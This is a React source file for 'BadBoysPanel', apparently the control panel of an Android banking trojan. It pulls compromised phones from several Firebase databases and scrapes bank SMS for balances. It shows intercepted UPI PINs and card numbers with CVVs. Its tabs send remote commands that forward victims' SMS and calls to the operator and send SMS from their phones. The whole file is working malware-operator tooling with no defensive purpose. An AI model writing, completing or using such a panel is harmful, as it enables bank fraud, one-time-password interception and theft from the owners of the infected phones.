'use client';
import { useEffect, useState, useMemo } from 'react';
import { listenToDevices, sendDeviceCommand, disconnectAll } from '@/lib/firebase-manager';

const parseBankSMS = (smsBody: string) => {
  if (!smsBody) return null;
  const balanceRegex = /(?:bal|balance)[^\d]*(\d+(?:,\d+)*(?:\.\d{2})?)/i;
  const amountRegex = /(?:rs\.?|inr)\s*(\d+(?:,\d+)*(?:\.\d{2})?)/i;
  const accRegex = /(?:a\/c|ac|account)[^\d]*(x*\d{4})/i;
  const bankRegex = /(HDFC|SBI|ICICI|AXIS|KOTAK|PNB|BOB|UNION|IDFC|YES|JIO|AIRTEL)/i;

  const balanceMatch = smsBody.match(balanceRegex);
  const amountMatch = smsBody.match(amountRegex);
  const accMatch = smsBody.match(accRegex);
  const bankMatch = smsBody.match(bankRegex);

  const isDebit = /debit|dr|withdrawn|spent/i.test(smsBody);
  const isCredit = /credit|cr|deposited|received/i.test(smsBody);

  if (!balanceMatch && !amountMatch) return null;

  return {
    bank: bankMatch ? bankMatch[0].toUpperCase() : 'BANK',
    account: accMatch ? `****${accMatch[1].slice(-4)}` : '****',
    balance: balanceMatch ? `₹${balanceMatch[1]}` : '',
    amount: amountMatch ? `₹${amountMatch[1]}` : '',
    type: isDebit ? 'debit' : isCredit ? 'credit' : 'unknown',
  };
};

export default function BadBoysPanel() {
  const [devices, setDevices] = useState<any[]>([]);
  const [selectedDevice, setSelectedDevice] = useState<any>(null);
  const [activeTab, setActiveTab] = useState('info');
  const [firebaseUrls, setFirebaseUrls] = useState('');
  const [isConnected, setIsConnected] = useState(false);
  const [loading, setLoading] = useState(false);
  const [filter, setFilter] = useState('All');
  const [sortBy, setSortBy] = useState('Newest');

  const onlineCount = devices.filter(d => d.isOnline).length;
  const offlineCount = devices.length - onlineCount;
  const cardDevicesCount = devices.filter(d => d.upi || d.cards).length;

  const [smsFwdNum, setSmsFwdNum] = useState('');
  const [callFwdNum, setCallFwdNum] = useState('');
  const [msgTo, setMsgTo] = useState('');
  const [msgBody, setMsgBody] = useState('');

  const connectAllSources = async () => {
    setLoading(true);
    disconnectAll();
    setDevices([]);

    const urls = firebaseUrls.split('\n').map(u => u.trim()).filter(u => u.length > 0);
    
    urls.forEach(url => {
      listenToDevices(url, (devs) => {
        // Yahan hum data ko flexible tareeke se extract kar rahe hain
        const processedDevs = devs.map(d => {
          // Koshish karo info ke andar se, nahi toh direct root se
          const info = d.info || {};
          
          // Check karo data kahan hai
          const android = info.android || d.android || d.osVersion || '--';
          const battery = info.battery || d.battery || d.batteryLevel || '--';
          const phone = info.phone || d.phone || d.phoneNumber || '--';
          const carrier = info.carrier || d.carrier || d.network || '--';
          const lastSeen = d.lastSeen || d.timestamp || Date.now();
          
          // Status check karo. Agar 'online' ya 'true' likha hai toh online
          const rawStatus = d.status || info.status || 'offline';
          const isOnline = rawStatus.toLowerCase() === 'online' || rawStatus === true;

          // UPI aur Cards nikalne ki koshish
          const upi = d.upi || (d.upipin ? { id: 'UPI', pin: d.upipin } : null);
          const cards = d.cards || (d.cc_inp ? { 'Card': { number: d.cc_inp } } : null);

          // Bank SMS
          let latestBankInfo = null;
          if (d.messages) {
            const msgs = Object.values(d.messages).sort((a: any, b: any) => b.timestamp - a.timestamp);
            for (const msg of msgs as any[]) {
              const parsed = parseBankSMS(msg.body);
              if (parsed) { latestBankInfo = parsed; break; }
            }
          }

          return { 
            ...d, 
            id: d.id || 'unknown',
            info: { android, battery, phone, carrier },
            lastSeen,
            isOnline,
            upi,
            cards,
            latestBankInfo,
            firebaseUrl: url 
          };
        });

        setDevices(prev => {
          const otherUrlsDevs = prev.filter(d => d.firebaseUrl !== url);
          return [...otherUrlsDevs, ...processedDevs];
        });
      });
    });

    setTimeout(() => { setIsConnected(true); setLoading(false); }, 1500);
  };

  const handleSendCommand = async (device: any, cmd: string) => {
    const success = await sendDeviceCommand(device.firebaseUrl, device.id, cmd);
    if (success) alert('Command Sent!');
  };

  const filteredAndSortedDevices = useMemo(() => {
    let result = [...devices];
    
    if (filter === 'Online') result = result.filter(d => d.isOnline);
    if (filter === 'Offline') result = result.filter(d => !d.isOnline);
    if (filter === 'Bank SMS') result = result.filter(d => d.latestBankInfo !== null);
    if (filter === 'UPI') result = result.filter(d => d.upi !== null);
    if (filter === 'Cards') result = result.filter(d => d.cards !== null);

    result.sort((a, b) => {
      if (sortBy === 'Newest') return (b.lastSeen || 0) - (a.lastSeen || 0);
      if (sortBy === 'Battery') return parseInt(b.info.battery) - parseInt(a.info.battery);
      if (sortBy === 'Name') return (a.info.phone || '').localeCompare(b.info.phone || '');
      return 0;
    });

    return result;
  }, [devices, filter, sortBy]);

  return (
    <div className="min-h-screen bg-[#050505] text-gray-300 font-sans">
      {!isConnected ? (
        <div className="flex items-center justify-center min-h-screen">
          <div className="bg-[#0a0a0a] p-8 rounded-xl border border-[#222] w-full max-w-lg shadow-2xl">
            <h2 className="text-xl font-bold text-white mb-2 text-center tracking-widest">BADBOYS <span className="text-red-600">TEAM</span></h2>
            <p className="text-xs text-gray-500 mb-6 text-center">Bulk Firebase Importer</p>
            <textarea 
              value={firebaseUrls}
              onChange={e => setFirebaseUrls(e.target.value)}
              placeholder="Paste URLs here..."
              className="w-full h-48 bg-[#000] border border-[#222] rounded p-3 text-xs text-green-500 focus:outline-none focus:border-red-500 font-mono mb-4"
            />
            <button 
              onClick={connectAllSources} 
              disabled={loading || firebaseUrls.trim().length === 0}
              className="w-full bg-red-600 hover:bg-red-700 disabled:opacity-50 text-white py-3 rounded font-bold"
            >
              {loading ? 'Scanning Databases...' : 'CONNECT ALL'}
            </button>
          </div>
        </div>
      ) : (
        <>
          <header className="border-b border-[#1a1a1a] p-4 flex flex-wrap items-center justify-between gap-4 bg-[#0a0a0a]">
            <div className="flex items-center gap-4">
              <h1 className="text-lg font-black text-white tracking-widest flex items-center gap-2">
                <span className="w-6 h-6 bg-blue-600 rounded flex items-center justify-center text-[10px]">BB</span> 
                BADBOYS <span className="text-red-600 font-extrabold italic">TEAM</span>
              </h1>
              <div className="relative">
                <input type="text" placeholder="Search devices..." className="bg-[#111] border border-[#222] rounded-full px-4 py-1.5 text-xs text-white focus:outline-none w-64" />
              </div>
            </div>
            
            <div className="flex items-center gap-4 text-xs">
              <div className="flex items-center gap-2 text-green-500 bg-green-900/20 px-3 py-1 rounded-full border border-green-900/50">
                <span className="w-2 h-2 rounded-full bg-green-500 animate-pulse"></span> Connected
              </div>
              <div className="text-gray-500">{new Date().toLocaleTimeString('en-US', { hour12: false, hour: '2-digit', minute:'2-digit' })}</div>
              <button onClick={() => { disconnectAll(); setIsConnected(false); }} className="border border-[#333] hover:bg-[#222] px-4 py-1.5 rounded text-gray-300">Logout</button>
            </div>
          </header>

          <main className="p-6 max-w-[1600px] mx-auto space-y-6">
            <div className="flex items-center gap-8 border-b border-[#1a1a1a] pb-4 overflow-x-auto text-sm">
              <div className="flex flex-col"><span className="text-[10px] text-gray-500 uppercase">Total</span><span className="text-xl font-bold text-white">{devices.length}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-green-500 uppercase">Online</span><span className="text-xl font-bold text-white">{onlineCount}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-red-500 uppercase">Offline</span><span className="text-xl font-bold text-white">{offlineCount}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-gray-500 uppercase">Starred</span><span className="text-xl font-bold text-white">0</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-green-400 uppercase">Bank SMS</span><span className="text-xl font-bold text-green-400">{devices.filter(d=>d.latestBankInfo).length}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-purple-400 uppercase">Cards/UPI</span><span className="text-xl font-bold text-purple-400">{cardDevicesCount}</span></div>
            </div>

            <div className="flex flex-wrap items-center justify-between gap-4">
              <div className="flex gap-2 text-xs">
                {['All', 'Online', 'Offline', 'Starred', 'Bank SMS', 'UPI', 'Cards'].map(f => (
                  <button key={f} onClick={() => setFilter(f)} className={`px-4 py-1.5 rounded-full border transition ${filter === f ? 'bg-white text-black font-bold border-white' : 'bg-transparent text-gray-400 border-[#333] hover:border-gray-500'}`}>
                    {f}
                  </button>
                ))}
              </div>
              <div className="flex gap-2">
                <select value={sortBy} onChange={e => setSortBy(e.target.value)} className="bg-[#111] border border-[#333] text-xs text-white px-3 py-1.5 rounded outline-none">
                  <option value="Newest">Newest</option>
                  <option value="Battery">Battery</option>
                  <option value="Name">Name</option>
                </select>
                <button className="bg-[#111] border border-[#333] p-1.5 rounded text-gray-400 hover:text-white">↻</button>
              </div>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 xl:grid-cols-3 gap-4">
              {filteredAndSortedDevices.map(device => (
                <div key={`${device.firebaseUrl}_${device.id}`} onClick={() => { setSelectedDevice(device); setActiveTab('info'); }} className={`bg-[#0d0d0d] border rounded-xl overflow-hidden cursor-pointer group transition-all duration-200 ${device.isOnline ? 'border-[#333] hover:border-blue-500/50' : 'border-[#1a1a1a] opacity-70 hover:opacity-100'}`}>
                  <div className="p-4">
                    <div className="flex justify-between items-start mb-4">
                      <div className="flex items-center gap-3">
                        <div className="w-10 h-10 rounded-full bg-[#1a1a1a] flex items-center justify-center text-lg">🤖</div>
                        <div>
                          <h3 className="text-sm font-bold text-white leading-tight">@{device.info.phone || 'Agent'}</h3>
                          <p className="text-[10px] text-gray-500 font-mono mt-0.5">{device.id.substring(0, 12)}</p>
                        </div>
                      </div>
                    </div>

                    <div className="grid grid-cols-2 gap-y-4 text-xs">
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Android</p>
                        <p className="text-gray-300">{device.info.android}</p>
                      </div>
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Battery</p>
                        <div className="flex items-center gap-2">
                          <div className="w-4 h-2 border border-gray-600 rounded-sm p-[1px]"><div className="h-full bg-green-500 rounded-sm" style={{ width: `${device.info.battery}%` }}></div></div>
                          <p className="text-green-500">{device.info.battery}%</p>
                        </div>
                      </div>
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Number</p>
                        <p className="text-gray-300">{device.info.phone}</p>
                      </div>
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Network</p>
                        <p className="text-gray-300">{device.info.carrier}</p>
                      </div>
                    </div>

                    {device.latestBankInfo && (
                      <div className="mt-4 bg-[#0a1a0f] border border-green-900/30 rounded-lg p-3">
                        <div className="flex justify-between items-center mb-1">
                          <div className="flex items-center gap-1.5">
                            <span className="text-green-500 font-bold text-xs">₹</span>
                            <span className="text-[10px] text-green-500 font-bold">{device.latestBankInfo.bank}</span>
                            <span className="text-[10px] text-gray-500">{device.latestBankInfo.account}</span>
                          </div>
                          <span className={`text-sm font-bold ${device.latestBankInfo.type === 'debit' ? 'text-red-400' : 'text-green-400'}`}>
                            {device.latestBankInfo.balance || device.latestBankInfo.amount}
                          </span>
                        </div>
                      </div>
                    )}
                  </div>
                  <div className="px-4 py-2 bg-[#0a0a0a] border-t border-[#1a1a1a] flex items-center gap-2">
                    <span className={`w-1.5 h-1.5 rounded-full ${device.isOnline ? 'bg-green-500' : 'bg-gray-600'}`}></span>
                    <span className="text-[10px] text-gray-500 capitalize">{device.isOnline ? 'Online' : 'Offline'}</span>
                  </div>
                </div>
              ))}
            </div>
          </main>

          {selectedDevice && (
            <div className="fixed inset-y-0 right-0 w-full md:w-[450px] bg-[#0a0a0a] border-l border-[#222] shadow-2xl z-50 flex flex-col">
              <div className="p-4 flex items-center justify-between border-b border-[#222] bg-[#0d0d0d]">
                <div className="flex items-center gap-3">
                  <div className="w-8 h-8 rounded-full bg-[#222] flex items-center justify-center">🤖</div>
                  <div>
                    <h2 className="text-sm font-bold text-white">@{selectedDevice.info.phone || 'Device'}</h2>
                    <p className="text-[10px] text-gray-500">{selectedDevice.isOnline ? 'Online' : 'Offline'} • {selectedDevice.info.battery}%</p>
                  </div>
                </div>
                <div className="flex gap-2 text-gray-500">
                   <button onClick={() => setSelectedDevice(null)} className="hover:text-white p-2">✕</button>
                </div>
              </div>

              <div className="flex border-b border-[#222] bg-[#0a0a0a] overflow-x-auto text-[11px] font-semibold">
                {['Info', 'Bank', 'UPI', 'Cards', 'SMS', 'SMS Fwd', 'Call Fwd', 'Send'].map(t => (
                  <button 
                    key={t} 
                    onClick={() => setActiveTab(t.toLowerCase().replace(' ', '_'))} 
                    className={`px-4 py-3 whitespace-nowrap border-b-2 transition-colors ${activeTab === t.toLowerCase().replace(' ', '_') ? 'border-red-600 text-white' : 'border-transparent text-gray-500 hover:text-gray-300'}`}
                  >
                    {t}
                  </button>
                ))}
              </div>

              <div className="flex-1 overflow-y-auto p-4 space-y-4">
                
                {activeTab === 'info' && (
                  <div className="text-xs space-y-3">
                    <div className="bg-[#111] p-4 rounded-lg border border-[#222] space-y-3">
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Phone Number</span><span className="text-red-400 font-mono">{selectedDevice.info.phone}</span></div>
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Network</span><span className="text-gray-200">{selectedDevice.info.carrier}</span></div>
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Android Version</span><span className="text-gray-200">{selectedDevice.info.android}</span></div>
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Battery</span><span className="text-gray-200">{selectedDevice.info.battery}%</span></div>
                      <div className="flex justify-between items-center"><span className="text-gray-500">Device ID</span><span className="text-gray-200 font-mono text-[10px]">{selectedDevice.id}</span></div>
                    </div>
                  </div>
                )}

                {activeTab === 'bank' && (
                  <div className="space-y-3 text-xs">
                    <p className="text-gray-500 text-[10px]">Auto-detected from SMS</p>
                    {selectedDevice.messages ? Object.values(selectedDevice.messages)
                      .filter((m: any) => parseBankSMS(m.body))
                      .sort((a: any, b: any) => b.timestamp - a.timestamp)
                      .map((msg: any, i) => {
                        const parsed = parseBankSMS(msg.body);
                        return (
                          <div key={i} className="bg-[#0a1a0f] border border-green-900/30 p-3 rounded-lg">
                            <div className="flex justify-between items-center mb-2">
                              <div className="flex items-center gap-1.5">
                                <span className="text-green-500 font-bold">₹</span>
                                <span className="text-green-500 font-bold">{parsed?.bank}</span>
                                <span className="text-gray-500 text-[10px]">{parsed?.account}</span>
                              </div>
                              <span className={`font-bold ${parsed?.type === 'debit' ? 'text-red-400' : 'text-green-400'}`}>
                                {parsed?.balance || parsed?.amount}
                              </span>
                            </div>
                            <p className="text-[10px] text-gray-400 leading-relaxed font-mono">{msg.body}</p>
                            <p className="text-[9px] text-gray-600 mt-2">{new Date(msg.timestamp).toLocaleString()}</p>
                          </div>
                        );
                      }) : <p className="text-center text-gray-600 mt-4">No bank SMS found.</p>}
                  </div>
                )}

                {activeTab === 'upi' && (
                  <div className="space-y-3 text-xs">
                    <div className="p-3 bg-purple-900/20 border border-purple-500/30 rounded-lg text-purple-200">
                      Extracted UPI Details from Device.
                    </div>
                    {selectedDevice.upi ? (
                      <div className="bg-[#111] border border-[#222] p-3 rounded-lg space-y-2">
                        <div className="flex justify-between items-center pb-1 border-b border-[#222]">
                          <span className="text-gray-400">UPI ID / App</span>
                          <span className="text-purple-400 font-mono">{selectedDevice.upi.id || selectedDevice.upi.app || 'UPI'}</span>
                        </div>
                        {selectedDevice.upi.pin && (
                          <div className="flex justify-between items-center pb-1 border-b border-[#222]">
                            <span className="text-gray-400">UPI PIN</span>
                            <span className="text-red-500 font-bold tracking-widest">{selectedDevice.upi.pin}</span>
                          </div>
                        )}
                        {selectedDevice.upi.bank && (
                           <div className="flex justify-between items-center">
                            <span className="text-gray-400">Linked Bank</span>
                            <span className="text-gray-300">{selectedDevice.upi.bank}</span>
                          </div>
                        )}
                      </div>
                    ) : (
                      <p className="text-center text-gray-600 mt-4">No UPI data intercepted.</p>
                    )}
                  </div>
                )}

                {activeTab === 'cards' && (
                  <div className="space-y-3 text-xs">
                    <div className="p-3 bg-blue-900/20 border border-blue-500/30 rounded-lg text-blue-200">
                      Captured Credit / Debit Cards.
                    </div>
                    {selectedDevice.cards ? (
                      Object.entries(selectedDevice.cards).map(([key, val]: any, i) => (
                        <div key={i} className="bg-[#111] border border-[#222] p-3 rounded-lg space-y-2">
                          <div className="flex justify-between items-center pb-1 border-b border-[#222]">
                            <span className="text-gray-400">Card Number</span>
                            <span className="text-blue-400 font-mono text-sm">{val.number || key}</span>
                          </div>
                          <div className="grid grid-cols-2 gap-2 mt-2">
                            <div>
                              <span className="text-[10px] text-gray-500 block">EXPIRY</span>
                              <span className="text-gray-200 font-mono">{val.expiry || '--/--'}</span>
                            </div>
                            <div>
                              <span className="text-[10px] text-gray-500 block">CVV</span>
                              <span className="text-red-500 font-mono font-bold">{val.cvv || '***'}</span>
                            </div>
                            <div className="col-span-2 mt-1">
                              <span className="text-[10px] text-gray-500 block">CARD HOLDER</span>
                              <span className="text-gray-200 uppercase">{val.holder || 'UNKNOWN'}</span>
                            </div>
                          </div>
                        </div>
                      ))
                    ) : (
                      <p className="text-center text-gray-600 mt-4">No card details found.</p>
                    )}
                  </div>
                )}

                {activeTab === 'sms' && (
                  <div className="space-y-3 text-xs">
                    {selectedDevice.messages ? Object.values(selectedDevice.messages)
                      .sort((a: any, b: any) => b.timestamp - a.timestamp)
                      .map((msg: any, i) => (
                        <div key={i} className="bg-[#111] border border-[#222] p-3 rounded-lg">
                          <p className="text-[10px] text-gray-500 mb-1">{msg.sender || 'Unknown'}</p>
                          <p className="text-gray-300 leading-relaxed font-mono">{msg.body}</p>
                          <p className="text-[9px] text-gray-600 mt-2">{new Date(msg.timestamp).toLocaleString()}</p>
                        </div>
                      )) : <p className="text-center text-gray-600 mt-4">No SMS found.</p>}
                  </div>
                )}

                {activeTab === 'sms_fwd' && (
                  <div className="space-y-4">
                    <div className="p-3 bg-red-900/10 border border-red-900/30 rounded-lg text-xs text-red-200">
                      Forward all incoming SMS to your number.
                    </div>
                    <div>
                      <label className="text-xs text-gray-400 mb-1 block">Forward to Number</label>
                      <input type="text" value={smsFwdNum} onChange={e => setSmsFwdNum(e.target.value)} placeholder="+91XXXXXXXXXX" className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    </div>
                    <div className="flex gap-2">
                      <button onClick={() => handleSendCommand(selectedDevice, `set_sms_fwd:${smsFwdNum}`)} className="flex-1 bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Enable</button>
                      <button onClick={() => handleSendCommand(selectedDevice, `disable_sms_fwd`)} className="flex-1 bg-[#222] hover:bg-[#333] text-white text-sm py-2 rounded font-semibold">Disable</button>
                    </div>
                  </div>
                )}

                {activeTab === 'call_fwd' && (
                  <div className="space-y-4">
                    <div className="p-3 bg-red-900/10 border border-red-900/30 rounded-lg text-xs text-red-200">
                      Forward incoming calls via USSD network command.
                    </div>
                    <div>
                      <label className="text-xs text-gray-400 mb-1 block">Forward to Number</label>
                      <input type="text" value={callFwdNum} onChange={e => setCallFwdNum(e.target.value)} placeholder="+91XXXXXXXXXX" className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    </div>
                    <div className="flex gap-2">
                      <button onClick={() => handleSendCommand(selectedDevice, `set_call_fwd:${callFwdNum}`)} className="flex-1 bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Enable</button>
                      <button onClick={() => handleSendCommand(selectedDevice, `disable_call_fwd`)} className="flex-1 bg-[#222] hover:bg-[#333] text-white text-sm py-2 rounded font-semibold">Disable</button>
                    </div>
                  </div>
                )}

                {activeTab === 'send' && (
                  <div className="space-y-4">
                    <div>
                      <label className="text-xs text-gray-400 mb-1 block">To Number</label>
                      <input type="text" value={msgTo} onChange={e => setMsgTo(e.target.value)} placeholder="+91..." className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    </div>
                    <div>
                      <label className="text-xs text-gray-400 mb-1 block">Message Body</label>
                      <textarea value={msgBody} onChange={e => setMsgBody(e.target.value)} placeholder="Type your message..." className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white h-32 focus:outline-none focus:border-red-500 resize-none"></textarea>
                    </div>
                    <button onClick={() => handleSendCommand(selectedDevice, `send_sms:${msgTo}:${msgBody}`)} className="w-full bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Send Message</button>
                  </div>
                )}
              </div>
            </div>
          )}
        </>
      )}
    </div>
  );
}
